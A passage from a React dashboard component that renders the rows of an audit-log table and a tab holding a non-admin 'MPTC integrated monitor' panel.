                  <th scope="col" className="px-4 py-3">Details</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-800">
                {auditLogs.map((a) => (
                  <tr key={a.id} className="hover:bg-slate-800/40">
                    <td className="whitespace-nowrap px-4 py-3 font-mono text-slate-400">{formatUtc(a.created_at)}</td>
                    <td className="px-4 py-3 font-semibold text-white">{a.actor_username} <span className="text-emerald-400">({a.actor_role})</span></td>
                    <td className="px-4 py-3 font-mono text-cyan-300">{a.action}</td>
                    <td className="px-4 py-3 font-mono text-slate-300">{a.resource_type}#{a.resource_id}</td>
                    <td className="px-4 py-3 text-slate-300">{a.details}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        </section>
      )}

      {/* TAB 6: MPTC INTEGRATED MONITOR */}
      {tab === 'mptc' && (
        <section role="tabpanel">
          <MptcMonitorPanel
            isAdmin={false}
            onNotice={(type, text) => setFlash({ type, text })}
          />
        </section>
      )}
    </AppShell>
  );
}
